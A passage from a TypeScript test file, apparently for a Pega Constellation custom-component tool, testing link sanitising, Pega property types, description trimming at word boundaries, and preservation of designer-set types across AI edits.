  assert.doesNotMatch(files['config.json'], /Pega property\) \(property\)/);
});

test('links: cleaned markup passes the check again unchanged; an in-page anchor stays in the page (live pass 2026-12-05)', () => {
  const markup = '<h3 id="title">T</h3><p><a href="https://docs.pega.com">Pega docs</a> <a href="#title">Back</a></p>';
  const once = sanitizeMarkup(markup);
  assert.equal(once, '<h3 id="tpl-title">T</h3><p><a href="https://docs.pega.com" rel="noopener noreferrer" target="_blank">Pega docs</a> <a href="#tpl-title">Back</a></p>');
  // Imported, shared or stored packages hold the cleaned markup: the sanitiser's own rel/target are not reported.
  const again = sanitizeReport(once);
  assert.equal(again.html, once);
  assert.deepEqual(again.removed, []);
  // rel/target written by a person are replaced by the sanitiser's own, never kept as written.
  assert.equal(sanitizeMarkup('<a href="https://pega.com" target="_self" rel="opener">P</a>'), '<a href="https://pega.com" rel="noopener noreferrer" target="_blank">P</a>');
  assert.equal(sanitizeMarkup('<a href="#x" target="_blank">X</a>'), '<a href="#tpl-x">X</a>');
});

test('D4: a Pega property setting keeps its stated Pega type; other settings and unknown types do not', () => {
  const pkg = parseCustom(({ format: 'constellation-studio/custom@1', id: 'c1', name: 'Chilli', description: '', kind: 'template', markup: '<p>{{level}}</p>', version: 1, sample: {},
    settings: [{ key: 'level', label: 'Level', type: 'property', default: 'SpiceLevel', pegaType: 'Integer' }, { key: 'size', label: 'Size', type: 'text', default: 'm', pegaType: 'Integer' }, { key: 'other', label: 'Other', type: 'property', default: 'X', pegaType: 'Banana' }] }));
  assert.deepEqual(pkg.settings.map(setting => setting.pegaType ?? ''), ['Integer', '', '']);
});

// 2026-12-09: the chilli's description was cut at 500 characters mid-word ("burst from the tip a") and nobody was told.
test('a long description is kept up to 2000 characters and never cut mid-word without a mark', async () => {
  const { fitText, DESCRIPTION_MAX, parseCustom, CUSTOM_FORMAT } = await import('./custom-components.ts');
  const brief = 'A chilli fills with red. '.repeat(30) + 'At 5, flame tongues burst from the tip and it shakes.';
  assert.equal(parseCustom({ format: CUSTOM_FORMAT, name: 'Chilli', kind: 'template', markup: '<p>x</p>', description: brief }).description, brief);
  const long = 'Word '.repeat(600);
  const cut = fitText(long, DESCRIPTION_MAX);
  assert.ok(cut.length <= DESCRIPTION_MAX && cut.endsWith('…'));
  assert.match(cut, /Word…$/);
  const sentences = 'First sentence here. '.repeat(120);
  assert.match(fitText(sentences, 1000), /here\. …$/);
});

test('an AI change keeps the Pega type the designer gave a property setting', async () => {
  const { keepPegaTypes } = await import('./custom-components.ts');
  const before = [{ key: 'areas', label: 'Areas', type: 'property' as const, default: '', pegaType: 'Text' as const }, { key: 'hint', label: 'Hint', type: 'text' as const, default: '' }];
  const next = [{ key: 'areas', label: 'Areas', type: 'property' as const, default: '' }, { key: 'hint', label: 'Hint', type: 'text' as const, default: 'x' }, { key: 'other', label: 'Other', type: 'property' as const, default: '' }];
  const kept = keepPegaTypes(next, before);
  assert.equal(kept[0].pegaType, 'Text');
  assert.equal(kept[1].pegaType, undefined);
  assert.equal(kept[2].pegaType, undefined, 'a new property setting gets no invented type');
  assert.equal(keepPegaTypes([{ ...next[0], pegaType: 'Integer' }], before)[0].pegaType, 'Integer', 'a type the change sets wins');
});
